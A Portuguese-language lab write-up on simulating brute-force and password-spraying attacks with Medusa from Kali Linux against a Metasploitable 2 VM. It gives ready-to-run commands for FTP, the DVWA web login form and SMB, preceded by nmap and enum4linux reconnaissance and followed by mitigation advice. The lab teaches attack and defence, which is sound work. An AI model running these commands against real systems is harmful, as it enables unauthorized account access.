# Simulando um Ataque de Força Bruta e Mitigação com Kali Linux e Medusa

## Ambientes e Ferramentas Utilizadas

* **Atacante:** Kali Linux
* **Alvo:** Metasploitable 2 (com FTP, SMB e DVWA)
* **VirtualBox:** configurado com rede interna host-only para isolamento
* **Ferramenta principal:** `Medusa` (força bruta com paralelismo)
* **Arquivos auxiliares:** `users.txt` e `wordlist.txt`

---

## Comandos Utilizados

### 1. Reconhecimento básico

```bash
ping -c 4 <IP_ALVO>

```

```bash
nmap -sV -p 21,22,80,139,445 <IP_ALVO>

```

### 2. Força bruta em FTP (porta 21)

```bash
medusa -h <IP_ALVO> -U users.txt -P wordlist.txt -M ftp -f

```

**Validação do acesso:**

```bash
ftp <IP_ALVO>

```

### 3. Automação de tentativas em formulário Web — DVWA (porta 80)

```bash
medusa -h <IP_ALVO> -u admin -P wordlist.txt -M web-form -m FORM:"/dvwa/vulnerabilities/brute/index.php" -m DENY-SIGNAL:"Username and/or password incorrect" -m FORM-DATA:"get?username=^USER^&password=^PASS^&Login=Login" -m COOKIE:"security=low; PHPSESSID=<SEU_PHPSESSID>"

```

### 4. Password Spraying em SMB com enumeração

```bash
enum4linux -a <IP_ALVO>

```

```bash
medusa -h <IP_ALVO> -U users.txt -p wordlist.txt -M smbnt -t 2 -T 50

```

### 5. Testando acesso com SmbClient

```bash
smbclient -L //<IP_ALVO> -U <user>
```

---

## Recomendações de Mitigação

- desativar serviços desnecessários
- utilizar protocolos modernos, por exemplo, em vez de usar FTP, usar SFTP que usa criptografia e autenticação mais fortes
- utilizar senhas fortes, ou seja, senhas longas, contendo diferentes tipos de caracteres. Frases mnemônicas são preferenciais a senhas tradicionais de cerca de 8 caracteres, pois são fáceis de lembrar e difíceis de quebrar
- trocar as senhas periodicamente
- se possível, usar autenticação multifator e bloqueio de IPs por número de tentativas
- manter os softwares atualizados
- realizar auditorias periódicas
- segmentação de redes para separar serviços expostos (como webpage e outros servidores localizados na DMZ) de serviços internos como base de dados e outros servidores
- utilizar proxies e firewalls como barreiras a mais, protegendo sistema
- monitorar o sistema com IDS e IPS, e configurá-los para gerar alertas contra atividades suspeitas (cuidado com falsos positivos e principalmente falsos negativos), e sistemas de detecção de comportamento anômalo
- educar os usuários sobre práticas básicas de segurança, como cautela contra phishing e uso de senhas fortes, não repetidas, ou até uso de chaves SSH ou OAuth como métodos alternativos de autenticação